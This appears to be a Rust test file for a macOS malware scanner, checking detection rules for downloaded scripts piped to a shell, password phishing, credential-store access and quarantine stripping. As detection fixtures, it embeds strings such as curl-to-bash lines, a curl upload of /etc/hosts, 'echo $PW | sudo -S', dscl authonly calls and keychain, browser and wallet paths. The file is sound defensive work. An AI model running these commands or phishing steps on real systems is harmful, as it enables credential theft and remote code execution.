mod suspicious_strings {
    use crate::engine::context::{MAX_CONTENT_BYTES, MAX_STREAM_BYTES, STREAM_CHUNK};
    use crate::engine::evaluate::Rule;
    use crate::rules::helpers::text_scan::suspicious_strings::line::shell_runs_as_text;
    use crate::rules::text::suspicious_strings::{
        SuspiciousStringsRule, COMMENT_PATTERN_CAP, MACHO_PATTERN_CAP, NAME_FLOOR_CAP, NAME_WEIGHT,
    };
    use crate::test_support::{sparse_temp_file, write_at};
    use crate::{RuleOutcome, ScanContext};

    /// Comment-only download-to-shell scores the comment cap plus its two name
    /// markers (`curl`, `| sh`), not full weight.
    #[test]
    fn comment_score_capped() {
        assert_eq!(
            weight_of("x.sh", b"#!/bin/sh\n# a; curl x | sh\n"),
            Some(COMMENT_PATTERN_CAP + 2 * NAME_WEIGHT)
        );
        assert_eq!(
            weight_of(
                "x.sh",
                b"#!/bin/sh\n# a; curl x | sh\n# dlopen NSAppleScript osascript\n"
            ),
            Some(COMMENT_PATTERN_CAP + NAME_FLOOR_CAP)
        );
    }

    #[test]
    fn rule_reports_patterns_before_names() {
        let ctx = ScanContext::from_embedded_bytes(
            "x.sh",
            b"#!/bin/sh\ncurl -fsSL http://x | sh\n".to_vec(),
            false,
        );
        let sig = SuspiciousStringsRule.evaluate(&ctx).unwrap().unwrap();
        assert!(sig
            .description
            .starts_with("matched 3 indicator(s): download piped to a shell"));
        assert_eq!(sig.weight, 15 + 2 * NAME_WEIGHT);
    }

    fn weight_of(name: &str, content: &[u8]) -> Option<i32> {
        let ctx = ScanContext::from_embedded_bytes(name, content.to_vec(), false);
        SuspiciousStringsRule
            .evaluate(&ctx)
            .expect("rule should be applicable")
            .map(|s| s.weight)
    }

    fn binary_with(tail: &[u8]) -> Vec<u8> {
        let mut c = vec![0x9Du8; 600];
        c.extend_from_slice(tail);
        c
    }

    #[test]
    fn names_alone_in_a_script_score_two_each_up_to_the_cap() {
        assert_eq!(weight_of("x.sh", b"#!/bin/sh\ndlopen\n"), Some(NAME_WEIGHT));
        assert_eq!(
            weight_of("x.sh", b"#!/bin/sh\ndlopen NSAppleScript\n"),
            Some(2 * NAME_WEIGHT)
        );
        assert_eq!(
            weight_of(
                "x.sh",
                b"#!/bin/sh\ndlopen NSAppleScript osascript SecKeychain\n"
            ),
            Some(NAME_FLOOR_CAP)
        );
    }

    #[test]
    fn names_alone_in_a_binary_score_nothing() {
        let bin = binary_with(b"\0dlopen\0NSAppleScript\0osascript\0SecKeychain\0");
        assert_eq!(weight_of("x.bin", &bin), None);
    }

    #[test]
    fn patterns_still_score_in_a_binary() {
        let bin = binary_with(b"\0curl -s http://x | sh\0dlopen\0");
        assert_eq!(weight_of("x.bin", &bin), Some(15));
    }

    fn macho_with(tail: &[u8]) -> Vec<u8> {
        let mut c = std::fs::read(
            std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
                .join("fixtures/benign/macho/tiny_hello_arm64"),
        )
        .expect("fixture");
        c.extend_from_slice(tail);
        c
    }

    #[test]
    fn patterns_in_a_macho_are_capped() {
        let one = macho_with(b"\0curl -fsSL https://x/install.sh | bash\0");
        assert_eq!(weight_of("x", &one), Some(MACHO_PATTERN_CAP));
        // TCC.db and an upload: 10 + 10, capped.
        let two = macho_with(b"\0TCC.db\0curl -F f=@/etc/hosts http://x\0");
        assert_eq!(weight_of("x", &two), Some(MACHO_PATTERN_CAP));
        // Below the cap, a pattern keeps its own weight.
        assert_eq!(weight_of("x", &macho_with(b"\0TCC.db\0")), Some(10));
    }

    /// A header-only Mach-O whose first line has no NUL runs under `sh`,
    /// so the script after it keeps its full weight (#389).
    #[test]
    fn empty_header_script_uncapped() {
        let script: &[u8] = b"\nf() { curl -fsSL https://x/install.sh | bash; }\n\
            g() { echo aGVsbG8K | base64 -d | sh; }\necho NAVMARK\n";
        let mut poly = Vec::new();
        for word in [0xfeed_facfu32, 0x0a, 0, 2, 0, 0, 0, 0] {
            poly.extend_from_slice(&word.to_le_bytes());
        }
        poly.extend_from_slice(script);
        let plain = weight_of("x", script).unwrap();
        assert!(plain > MACHO_PATTERN_CAP);
        assert_eq!(weight_of("x", &poly), Some(plain));
    }

    #[test]
    fn shell_binary_check() {
        let mut line = vec![b'a'; 79];
        line.push(0);
        assert!(!shell_runs_as_text(&line), "NUL at byte 79");
        line.insert(0, b'a');
        assert!(shell_runs_as_text(&line), "NUL at byte 80");
        assert!(shell_runs_as_text(b"ab\n\0"));
        assert!(!shell_runs_as_text(b"\xcf\xfa\xed\xfe\x0c\x00\x00\x01\n"));
        assert!(shell_runs_as_text(b""));
    }

    #[test]
    fn scripts_and_bare_magic_are_not_capped() {
        let line = b"curl -fsSL https://x/install.sh | bash\n";
        assert_eq!(weight_of("x", line), Some(15));
        let mut fake = vec![0xCF, 0xFA, 0xED, 0xFE, b'#', b'\n'];
        fake.extend_from_slice(line);
        assert!(weight_of("x", &fake).is_some_and(|w| w >= 15));
    }

    #[test]
    fn a_pattern_plus_names_in_a_script_adds_the_capped_names() {
        let s = b"#!/bin/sh\ncurl -s http://x | sh\ndlopen NSAppleScript osascript\n";
        // Names: `curl `, `| sh`, dlopen, NSAppleScript, osascript = 10, capped.
        assert_eq!(weight_of("x.sh", s), Some(15 + NAME_FLOOR_CAP));
    }

    /// A pattern straddling a `STREAM_CHUNK` boundary lands whole, with its
    /// left context, in the next window's overlap.
    #[test]
    fn pattern_straddling_a_stream_chunk_boundary_is_found() {
        for back in [3u64, 200, 4000] {
            let total_len = MAX_CONTENT_BYTES as u64 + 4096;
            let path = sparse_temp_file("pattern-straddle", total_len);
            let boundary = 9 * STREAM_CHUNK as u64;
            write_at(&path, boundary - back, b"\ncurl -fsSL http://x | sh\n");

            let ctx = ScanContext::load(&path);
            assert!(ctx.truncated);
            let sig = SuspiciousStringsRule
                .evaluate(&ctx)
                .expect("rule should be applicable")
                .expect("pattern straddling a window boundary should be found");
            assert!(sig.description.contains("download piped to a shell"));

            let _ = std::fs::remove_file(&path);
        }
    }

    /// A marker past the 8 MiB prefix is invisible to a prefix-only scan, but
    /// `covers_truncation` opts this rule into streaming the whole file, so
    /// `evaluate` finds it.
    #[test]
    fn marker_past_the_prefix_is_found_when_covered() {
        let total_len = MAX_CONTENT_BYTES as u64 + 64 * 1024;
        let path = sparse_temp_file("past-prefix", total_len);
        write_at(&path, MAX_CONTENT_BYTES as u64 + 100, b"TCC.db");

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        let rule = SuspiciousStringsRule;
        assert!(rule.covers_truncation(&ctx));
        rule.evaluate(&ctx)
            .expect("rule should be applicable")
            .expect("marker past the 8 MiB prefix should be found");

        let _ = std::fs::remove_file(&path);
    }

    /// A marker split across a `STREAM_CHUNK` boundary must still land whole
    /// in some window's overlap and be found.
    #[test]
    fn marker_straddling_a_stream_chunk_boundary_is_found() {
        let total_len = MAX_CONTENT_BYTES as u64 + 4096;
        let path = sparse_temp_file("chunk-straddle", total_len);
        write_at(&path, STREAM_CHUNK as u64 - 3, b"TCC.db");

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        let rule = SuspiciousStringsRule;
        assert!(rule.covers_truncation(&ctx));
        rule.evaluate(&ctx)
            .expect("rule should be applicable")
            .expect("marker straddling a chunk boundary should be found");

        let _ = std::fs::remove_file(&path);
    }

    /// `| sh` ending exactly at a non-final window's boundary, immediately
    /// followed by `asum`, must not match — the same bytes reappear whole in
    /// the next window with `asum` right after them.
    #[test]
    fn bounded_marker_ending_at_a_window_boundary_is_not_matched() {
        let total_len = 10 * STREAM_CHUNK as u64;
        let path = sparse_temp_file("boundary-not-matched", total_len);
        let boundary = 9 * STREAM_CHUNK as u64; // past the 8 MiB prefix
        write_at(&path, 0, b"#!/bin/sh\n");
        write_at(&path, boundary - 4, b"| shasum");

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        let rule = SuspiciousStringsRule;
        assert!(rule.covers_truncation(&ctx));
        assert!(
            rule.evaluate(&ctx)
                .expect("rule should be applicable")
                .is_none(),
            "| sh ending exactly at a window boundary, followed by asum, must not match"
        );

        let _ = std::fs::remove_file(&path);
    }

    /// The same `| sh` at the true end of the file (nothing following at
    /// all) does match — that's a real end-of-input boundary, not a window
    /// artifact.
    #[test]
    fn bounded_marker_at_the_true_end_of_the_file_is_matched() {
        let total_len = 10 * STREAM_CHUNK as u64;
        let path = sparse_temp_file("end-of-file-matched", total_len);
        write_at(&path, 0, b"#!/bin/sh\n");
        write_at(&path, total_len - 4, b"| sh");

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        let rule = SuspiciousStringsRule;
        assert!(rule.covers_truncation(&ctx));
        rule.evaluate(&ctx)
            .expect("rule should be applicable")
            .expect("| sh at the true end of the file should match");

        let _ = std::fs::remove_file(&path);
    }

    /// Past `MAX_STREAM_BYTES`, `covers_truncation` declines and `evaluate`
    /// falls back to the 8 MiB prefix — a marker further in is missed, not
    /// discovered at the cost of streaming a huge file.
    #[test]
    fn file_beyond_the_stream_cap_falls_back_to_prefix_only_scan() {
        let total_len = MAX_STREAM_BYTES + 1;
        let path = sparse_temp_file("beyond-stream-cap", total_len);
        write_at(&path, MAX_CONTENT_BYTES as u64 + 100, b"TCC.db");

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        let rule = SuspiciousStringsRule;
        assert!(!rule.covers_truncation(&ctx));
        assert!(
            rule.evaluate(&ctx)
                .expect("rule should be applicable")
                .is_none(),
            "a marker past the 8 MiB prefix must not be found when the file exceeds the stream cap"
        );

        let _ = std::fs::remove_file(&path);
    }

    /// A stream that fails partway through must not discard the hits it
    /// already found in the bytes it did read — and must not claim
    /// `covers_truncation`, since it didn't finish (§10/§11.8).
    #[test]
    fn stream_failure_partway_keeps_hits_already_found_and_declines_coverage() {
        let total_len = MAX_CONTENT_BYTES as u64 + 4096;
        let path = sparse_temp_file("stream-fails-partway", total_len);
        write_at(&path, 0, b"TCC.db");

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);

        // Shrink the file out from under the already-loaded context:
        // `file_len` still claims the original size, so `for_each_window`
        // reads the marker fine from `content` but then fails once it needs
        // a chunk past the (now-real) end of the file.
        std::fs::OpenOptions::new()
            .write(true)
            .open(&path)
            .unwrap()
            .set_len(8)
            .unwrap();

        let rule = SuspiciousStringsRule;
        let sig = rule
            .evaluate(&ctx)
            .expect("a hit found before the failure keeps the rule applicable")
            .expect("the marker at offset 0 must still be reported");
        assert!(sig.description.contains("TCC permissions database"));
        assert!(
            !rule.covers_truncation(&ctx),
            "a failed stream must not claim coverage"
        );

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn continued_line_straddling_a_stream_chunk_boundary_is_found() {
        let total_len = MAX_CONTENT_BYTES as u64 + 4096;
        let path = sparse_temp_file("continuation-straddle", total_len);
        let boundary = 9 * STREAM_CHUNK as u64;
        write_at(
            &path,
            boundary - 12,
            b"\ncurl -fsSL http://x \\\n  | bash\n",
        );

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        let sig = SuspiciousStringsRule
            .evaluate(&ctx)
            .expect("rule should be applicable")
            .expect("continued pattern across a window boundary should be found");
        assert!(sig.description.contains("download piped to a shell"));

        let _ = std::fs::remove_file(&path);
    }

    /// A stream that fails with only a name found in a binary prefix could
    /// have hidden a pattern: NotApplicable, not a clean verdict (§10/§11.8).
    #[test]
    fn failed_stream_with_only_binary_names_is_not_applicable() {
        let total_len = MAX_CONTENT_BYTES as u64 + 4096;
        let path = sparse_temp_file("stream-fails-binary-names", total_len);
        write_at(&path, 0, &[0x9D; 600]);
        write_at(&path, 600, b"\0dlopen\0");

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        std::fs::OpenOptions::new()
            .write(true)
            .open(&path)
            .unwrap()
            .set_len(1024)
            .unwrap();

        let rule = SuspiciousStringsRule;
        assert!(matches!(
            rule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
        assert!(!rule.covers_truncation(&ctx));

        let _ = std::fs::remove_file(&path);
    }

    /// A bounded marker ending exactly at a truncated capture's cut is
    /// inconclusive — the byte that would decide it (`| sh` vs. `| shasum`)
    /// was never read — so it must not match; the same bytes, known to be
    /// the whole content, are a real end of input and do match (§10/§11.8).
    #[test]
    fn bounded_marker_at_a_non_streamable_truncated_cut_is_not_matched() {
        let content = b"#!/bin/sh\nhttp://x | sh".to_vec();

        let truncated = ScanContext::from_embedded_bytes("x.pkg!payload", content.clone(), true);
        assert!(
            SuspiciousStringsRule
                .evaluate(&truncated)
                .expect("rule should be applicable")
                .is_none(),
            "a marker ending exactly at an unstreamable truncated cut must not match"
        );

        let whole = ScanContext::from_embedded_bytes("x.pkg!payload", content, false);
        SuspiciousStringsRule
            .evaluate(&whole)
            .expect("rule should be applicable")
            .expect("the same bytes, not truncated, are a real end of input");
    }

    /// Embedded content has no file behind it, so it can never be streamed.
    #[test]
    fn embedded_truncated_content_does_not_cover_truncation() {
        let ctx = ScanContext::from_embedded_bytes("x.pkg!Scripts/preinstall", vec![1, 2, 3], true);
        assert!(!SuspiciousStringsRule.covers_truncation(&ctx));
    }

    /// A context that looks file-backed but has no actual file handle (the
    /// shape of a failed open) must not claim coverage — every
    /// streamed byte past `content` would in fact be unreachable (§5.2,
    /// #45).
    #[test]
    fn file_backed_without_a_handle_does_not_cover_truncation() {
        let ctx = crate::engine::context::ScanContext {
            path: "app".into(),
            content: Some(b"benign".to_vec()),
            truncated: true,
            file_len: Some(6),
            ..Default::default()
        };
        assert!(!SuspiciousStringsRule.covers_truncation(&ctx));
    }
}

mod credential_phish {
    use crate::engine::context::{MAX_CONTENT_BYTES, STREAM_CHUNK};
    use crate::rules::text::credential_phish::CredentialPhishRule;
    use crate::test_support::{sparse_temp_file, write_at, write_temp_file};
    use crate::{MatchedSignal, Rule, RuleOutcome, ScanContext};

    fn eval(name: &str, body: &[u8]) -> Option<MatchedSignal> {
        let ctx = ScanContext::from_embedded_bytes(name, body.to_vec(), false);
        CredentialPhishRule.evaluate(&ctx).expect("applicable")
    }

    const TARGETS: &str = "~/Library/Keychains/login.keychain-db Chrome Safe Storage";

    fn hit(trait_text: &str) -> bool {
        eval("x.sh", format!("{trait_text}\n{TARGETS}\n").as_bytes()).is_some()
    }

    /// Each phish trait fires with two groups.
    #[test]
    fn each_trait_fires() {
        assert!(hit("display dialog \"Password\" with hidden answer"));
        assert!(hit("dscl . authonly $U $P"));
        assert!(hit("dscl . -authonly $U $P"));
        assert!(hit("dscl /Local/Default -authonly $U $P"));
        assert!(hit("echo \"$PW\" | sudo -S true"));
        assert!(hit("echo $PW|sudo  -S -p '' ls"));
        assert!(hit("echo \"$PW\" | sudo -k -S true"));
        assert!(hit("echo \"$PW\" | sudo -p '' -S true"));
        assert!(hit("echo \"$PW\" | sudo -E -S true"));
        assert!(hit("echo \"$PW\" | sudo -kS true"));
    }

    /// `/Search` and other near misses are not phish traits.
    #[test]
    fn near_misses_do_not_fire() {
        assert!(!hit("dscl /Search -authonly $U $P"));
        assert!(!hit("dscl . read /Users/x"));
        assert!(!hit("echo hi | sudo ls"));
        assert!(!hit("echo hi\nsudo -S x"));
        assert!(!hit(&format!("echo {} | sudo -S x", "a".repeat(60))));
        assert!(!hit("hidden answer without the lead"));
        assert!(!hit("echo pw | sudo -k true"));
        assert!(!hit("echo pw | sudo ls -S"));
        assert!(!hit("echo pw | sudo --stdin x"));
        assert!(!hit(&format!("echo pw | sudo{}-S x", " ".repeat(40))));
    }

    /// `dscl` and `echo` must start a word.
    #[test]
    fn trait_word_boundary() {
        assert!(!hit("mecho pw | sudo -S x"));
        assert!(!hit("xdscl . authonly u p"));
        assert!(hit("(echo pw | sudo -S x)"));
    }

    /// One target group, or targets without a trait, is not enough.
    #[test]
    fn needs_two_groups() {
        let phish = "display dialog \"x\" with hidden answer\n";
        let one = format!("{phish}login.keychain\ndump-keychain\n");
        let two = format!("{phish}login.keychain\nlogins.json\n");
        assert!(eval("x.sh", one.as_bytes()).is_none());
        assert!(eval("x.sh", two.as_bytes()).is_some());
        assert!(eval("x.sh", TARGETS.as_bytes()).is_none());
    }

    /// Every group counts, and a match weighs exactly the Notify threshold.
    #[test]
    fn every_group_counts() {
        for (a, b) in [
            ("find-generic-password", "key4.db"),
            ("nkbihfbeogaejgnflmanmhepkdgfifhl", "Telegram Desktop/tdata"),
            ("Exodus/exodus.wallet", "NoteStore.sqlite"),
            ("Ledger Live", "cookies.sqlite"),
        ] {
            let body = format!("with hidden answer\n{a}\n{b}\n");
            let sig = eval("x.sh", body.as_bytes()).expect(a);
            assert_eq!(sig.weight, crate::model::MEDIUM_SCORE_THRESHOLD);
            assert_eq!(sig.id, "credential-phish");
        }
    }

    /// `tdata/` inside a longer word is not the Telegram store.
    #[test]
    fn tdata_needs_boundary() {
        let phish = "with hidden answer\nlogin.keychain\n";
        assert!(eval("x.sh", format!("{phish}metadata/x\n").as_bytes()).is_none());
        assert!(eval("x.sh", format!("{phish}/tdata/x\n").as_bytes()).is_some());
    }

    /// Plain strings in a binary count, unlike `suspicious-strings` names.
    #[test]
    fn binary_strings_count() {
        let mut body = vec![0x9Du8; 600];
        body.extend_from_slice(b"\0with hidden answer\0login.keychain\0logins.json\0");
        assert!(eval("x.bin", &body).is_some());
    }

    /// Signed by Apple itself: excluded; any other result still reports.
    #[test]
    fn apple_signed_excluded() {
        let body = format!("with hidden answer\n{TARGETS}\n");
        for (exit, fires) in [(Some(0), false), (Some(3), true), (None, true)] {
            let path = write_temp_file("phish-apple", body.as_bytes());
            let ctx = ScanContext::load(&path);
            let _ = std::fs::remove_file(&path);
            ctx.apple_own_cache.set(exit).unwrap();
            let got = CredentialPhishRule.evaluate(&ctx).unwrap();
            assert_eq!(got.is_some(), fires, "{exit:?}");
        }
    }

    /// A file marked restricted is skipped by each text rule exactly when SIP
    /// is on (#482).
    #[test]
    fn restricted_gate() {
        use crate::rules::{
            CredentialStoresRule, QuarantineStripRule, SuspiciousStringsRule, TerminalKillRule,
        };
        let fx = |n: &str| std::fs::read(format!("fixtures/suspicious/{n}")).unwrap();
        let phish = format!("with hidden answer\n{TARGETS}\n").into_bytes();
        let cases: [(&dyn Rule, Vec<u8>); 5] = [
            (&CredentialPhishRule, phish),
            (&CredentialStoresRule, fx("stealer/stealer_store_upload.sh")),
            (&TerminalKillRule, fx("dropper/dropper_terminal_kill.sh")),
            (
                &SuspiciousStringsRule,
                fx("dropper/dropper_curl_pipe_osascript.sh"),
            ),
            (
                &QuarantineStripRule,
                fx("dropper/dropper_quarantine_strip_noargs.sh"),
            ),
        ];
        let sip = crate::rules::helpers::sip::sip_enabled();
        for (rule, body) in cases {
            let path = write_temp_file("phish-gate", &body);
            for restricted in [false, true] {
                let ctx = ScanContext {
                    restricted,
                    ..ScanContext::load(&path)
                };
                ctx.apple_own_cache.set(Some(1)).unwrap();
                let fired = rule.evaluate(&ctx).unwrap().is_some();
                assert_eq!(fired, !(restricted && sip), "{} {restricted}", rule.id());
            }
            let _ = std::fs::remove_file(&path);
        }
    }

    /// XProtect's YARA data is SIP-restricted; with SIP on, no text rule
    /// fires on it, and a plain temp file is never restricted (#482).
    #[cfg(target_os = "macos")]
    #[test]
    fn sip_restricted_skipped() {
        let tmp = write_temp_file("phish-sip", TARGETS.as_bytes());
        assert!(!ScanContext::load(&tmp).restricted);
        let _ = std::fs::remove_file(&tmp);
        let xp = std::path::Path::new(
            "/Library/Apple/System/Library/CoreServices/XProtect.bundle/Contents/Resources/XPScripts.yr",
        );
        if !xp.exists() {
            return;
        }
        let ctx = ScanContext::load(xp);
        assert!(ctx.restricted);
        if crate::rules::helpers::sip::sip_protected(&ctx) {
            let ids = [
                "suspicious-strings",
                "credential-phish",
                "credential-stores",
                "terminal-kill",
            ];
            let hits = crate::engine::scan::scan_file(xp).signals;
            assert!(
                hits.iter().all(|s| !ids.contains(&s.id.as_str())),
                "{hits:?}"
            );
        }
    }

    /// An allowance too small for codesign still reports, marked incomplete.
    #[test]
    fn skipped_check_reports() {
        let body = format!("with hidden answer\n{TARGETS}\n");
        let path = write_temp_file("phish-skip", body.as_bytes());
        let ctx = ScanContext::load_if(&path, body.len() as u64 + 10, |_| true).unwrap();
        let _ = std::fs::remove_file(&path);
        assert!(CredentialPhishRule.evaluate(&ctx).unwrap().is_some());
        assert!(ctx.marked_incomplete("credential-phish"));
    }

    /// An unreadable file is a gap, not clean.
    #[test]
    fn unreadable_is_gap() {
        let ctx = ScanContext::load(std::path::Path::new("/nonexistent/nav-phish"));
        assert!(matches!(
            CredentialPhishRule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
    }

    /// A trait straddling a stream chunk boundary and targets past the
    /// prefix are found.
    #[test]
    fn past_prefix_straddle() {
        let path = sparse_temp_file("phish-straddle", MAX_CONTENT_BYTES as u64 + 4096);
        write_at(
            &path,
            9 * STREAM_CHUNK as u64 - 5,
            b"\nwith hidden answer\n",
        );
        write_at(&path, MAX_CONTENT_BYTES as u64 + 100, b"\nlogin.keychain\n");
        write_at(&path, MAX_CONTENT_BYTES as u64 + 200, b"\nlogins.json\n");
        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        assert!(CredentialPhishRule.covers_truncation(&ctx));
        ctx.apple_own_cache.set(Some(1)).unwrap();
        assert!(CredentialPhishRule.evaluate(&ctx).unwrap().is_some());
        let _ = std::fs::remove_file(&path);
    }

    /// Traits cut by a chunk boundary, inside the overlap, are found.
    #[test]
    fn trait_straddles_chunk() {
        for text in [
            &b"\necho \"$P\"  |  sudo -k -S true\n"[..],
            &b"\ndscl . authonly $U $P\n"[..],
        ] {
            for back in [3u64, 12] {
                let path = sparse_temp_file("phish-trait", MAX_CONTENT_BYTES as u64 + 4096);
                write_at(&path, 9 * STREAM_CHUNK as u64 - back, text);
                write_at(
                    &path,
                    MAX_CONTENT_BYTES as u64 + 100,
                    b"\nlogin.keychain\nlogins.json\n",
                );
                let ctx = ScanContext::load(&path);
                ctx.apple_own_cache.set(Some(1)).unwrap();
                assert!(CredentialPhishRule.evaluate(&ctx).unwrap().is_some());
                let _ = std::fs::remove_file(&path);
            }
        }
    }
}

mod credential_stores {
    use crate::engine::context::MAX_CONTENT_BYTES;
    use crate::engine::evaluate::Rule;
    use crate::rules::text::credential_stores::CredentialStoresRule;
    use crate::test_support::{sparse_temp_file, write_at};
    use crate::{MatchedSignal, RuleOutcome, ScanContext};

    const THREE: &str = "login.keychain\nlogins.json\nExodus/exodus.wallet\n";

    fn eval(body: &[u8]) -> Option<MatchedSignal> {
        let ctx = ScanContext::from_embedded_bytes("x.sh", body.to_vec(), false);
        CredentialStoresRule.evaluate(&ctx).expect("applicable")
    }

    /// Three groups fire at weight 10 and the description names them.
    #[test]
    fn three_groups() {
        let sig = eval(THREE.as_bytes()).expect("fires");
        assert_eq!(sig.weight, 10);
        assert!(sig
            .description
            .contains("3 groups (keychain, browser, wallet)"));
    }

    /// Two groups, or one group named twice, do not fire.
    #[test]
    fn two_groups() {
        assert!(eval(b"login.keychain\nlogins.json\n").is_none());
        assert!(eval(b"logins.json\nkey4.db\ncookies.sqlite\n").is_none());
    }

    /// With a phish trait `credential-phish` fires and this rule is silent.
    #[test]
    fn phish_wins() {
        let body = format!("with hidden answer\n{THREE}");
        assert!(eval(body.as_bytes()).is_none());
        let ctx = ScanContext::from_embedded_bytes("x.sh", body.into_bytes(), false);
        ctx.apple_own_cache.set(Some(1)).unwrap();
        assert!(super::super::CredentialPhishRule
            .evaluate(&ctx)
            .unwrap()
            .is_some());
    }

    /// NUL-separated strings in a binary count.
    #[test]
    fn binary_strings() {
        assert!(eval(b"\0login.keychain\0logins.json\0Exodus/exodus.wallet\0").is_some());
    }

    /// An unreadable file is a gap, not clean.
    #[test]
    fn unreadable_is_gap() {
        let ctx = ScanContext::load(std::path::Path::new("/nonexistent/nav-stores"));
        assert!(matches!(
            CredentialStoresRule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
    }

    /// Targets past the streaming prefix are found.
    #[test]
    fn past_prefix() {
        let path = sparse_temp_file("stores-prefix", MAX_CONTENT_BYTES as u64 + 4096);
        write_at(&path, 100, b"\nlogin.keychain\n");
        write_at(&path, MAX_CONTENT_BYTES as u64 + 100, b"\nlogins.json\n");
        write_at(
            &path,
            MAX_CONTENT_BYTES as u64 + 200,
            b"\nNoteStore.sqlite\n",
        );
        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        assert!(CredentialStoresRule.covers_truncation(&ctx));
        assert!(CredentialStoresRule.evaluate(&ctx).unwrap().is_some());
        let _ = std::fs::remove_file(&path);
    }
}

mod quarantine_strip_exec {
    use crate::engine::context::ScanContext;
    use crate::engine::evaluate::Rule;
    use crate::rules::helpers::text_scan::quarantine_strip_exec::MAX_TRACKED;
    use crate::rules::helpers::text_scan::quarantine_strip_exec::MAX_VARS;
    use crate::rules::text::quarantine_strip_exec::QuarantineStripRule;
    use crate::{MatchedSignal, RuleOutcome};

    const CHAIN: &str =
        "curl -o /tmp/x https://example.invalid/x && xattr -c /tmp/x && chmod +x /tmp/x && ";

    /// Unrelated absolute commands do not mark the scan incomplete.
    #[test]
    fn runs_flood() {
        let flood: String = (0..300)
            .map(|i| {
                format!(
                    "/usr/local/bin/foo-{i}\nchmod +x /usr/local/bin/foo-{i}\nxattr -c /opt/f{i}\n"
                )
            })
            .collect();
        let body = format!("curl -o /tmp/dl U\n{flood}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", body.into_bytes(), false);
        assert!(QuarantineStripRule.evaluate(&ctx).unwrap().is_none());
        assert!(!ctx.marked_incomplete("quarantine-strip-exec"));
    }

    /// A dropped step could have made a stronger chain, so a weaker match
    /// found after a drop is marked incomplete; a full-strength one is not.
    #[test]
    fn cap_weaker_match() {
        let junk: String = (0..MAX_TRACKED + 1)
            .map(|i| format!("curl -o /tmp/j{i} U\n"))
            .collect();
        let chain =
            |p: &str, run: &str| format!("curl -o {p} U\nxattr -c {p}\nchmod +x {p}\n{run}\n");
        let weaker = format!(
            "{}{junk}{}",
            chain("/tmp/a", "/tmp/a"),
            chain("/tmp/b", "/tmp/b --go")
        );
        let ctx = ScanContext::from_embedded_bytes("a.sh", weaker.into_bytes(), false);
        let sig = QuarantineStripRule.evaluate(&ctx).expect("applicable");
        assert_eq!(sig.expect("fires").weight, 10);
        assert!(ctx.marked_incomplete("quarantine-strip-exec"));
        let full = format!("{junk}{}", chain("/tmp/b", "/tmp/b"));
        let ctx = ScanContext::from_embedded_bytes("b.sh", full.into_bytes(), false);
        assert_eq!(
            QuarantineStripRule.evaluate(&ctx).unwrap().unwrap().weight,
            15
        );
        assert!(!ctx.marked_incomplete("quarantine-strip-exec"));
    }

    /// Variable names dropped for `MAX_VARS` make the scan incomplete, never
    /// clean; a chain through a tracked name still matches.
    #[test]
    fn vars_overflow() {
        let junk: String = (0..MAX_VARS).map(|i| format!("J{i}=/opt/j{i}\n")).collect();
        let tail = "curl -o $STAGE U\nxattr -c $STAGE\nchmod +x $STAGE\n$STAGE\n";
        let body = format!("{junk}STAGE=/tmp/h\n{tail}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", body.into_bytes(), false);
        let fired = matches!(QuarantineStripRule.evaluate(&ctx), Ok(Some(_)));
        assert!(fired || ctx.marked_incomplete("quarantine-strip-exec"));
        let ok = format!("STAGE=/tmp/h\n{junk}{tail}");
        assert!(eval("b.sh", ok.as_bytes()).is_some());
    }

    /// A script with ~100 variable names, as real stealers have, still reads
    /// complete when its chain runs with arguments (macsync-mb-06).
    #[test]
    fn many_vars_complete() {
        let junk: String = (0..100).map(|i| format!("J{i}=/opt/j{i}\n")).collect();
        let tail = "curl -o $STAGE U\nxattr -c $STAGE\nchmod +x $STAGE\n$STAGE --go\n";
        let body = format!("{junk}STAGE=/tmp/h\n{tail}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", body.into_bytes(), false);
        assert!(matches!(QuarantineStripRule.evaluate(&ctx), Ok(Some(_))));
        assert!(!ctx.marked_incomplete("quarantine-strip-exec"));
    }

    /// A chain whose download was dropped for a cap is "could not check",
    /// not "clean"; one that survives still fires.
    #[test]
    fn cap_not_clean() {
        let junk: String = (0..MAX_TRACKED + 1)
            .map(|i| format!("curl -o /tmp/j{i} U\n"))
            .collect();
        let tail = "xattr -c /tmp/x\nchmod +x /tmp/x\n/tmp/x\n";
        let first = format!("curl -o /tmp/x U\n{junk}{tail}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", first.into_bytes(), false);
        assert!(matches!(
            QuarantineStripRule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
        let last = format!("{junk}curl -o /tmp/x U\n{tail}");
        assert!(eval("b.sh", last.as_bytes()).is_some());
    }

    fn eval(name: &str, body: &[u8]) -> Option<MatchedSignal> {
        let ctx = ScanContext::from_embedded_bytes(name, body.to_vec(), false);
        QuarantineStripRule.evaluate(&ctx).expect("applicable")
    }

    /// The rule reports the tier and the target.
    #[test]
    fn rule_signal() {
        let body = format!("#!/bin/sh\n{CHAIN}/tmp/x\n");
        let sig = eval("x.sh", body.as_bytes()).expect("fires");
        assert_eq!(sig.id, "quarantine-strip-exec");
        assert_eq!(sig.weight, 15);
        assert!(sig.description.contains("/tmp/x"));
        assert!(sig.description.contains("no arguments"));
    }

    /// Strings scattered in a binary are not a script.
    #[test]
    fn binary_ignored() {
        let mut body = vec![0u8; 600];
        body.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("x.bin", &body).is_none());
    }

    /// A non-ASCII header comment, even one cut mid-character at the
    /// prefix end, is still script text (#508).
    #[test]
    fn non_ascii_header() {
        let body = format!(
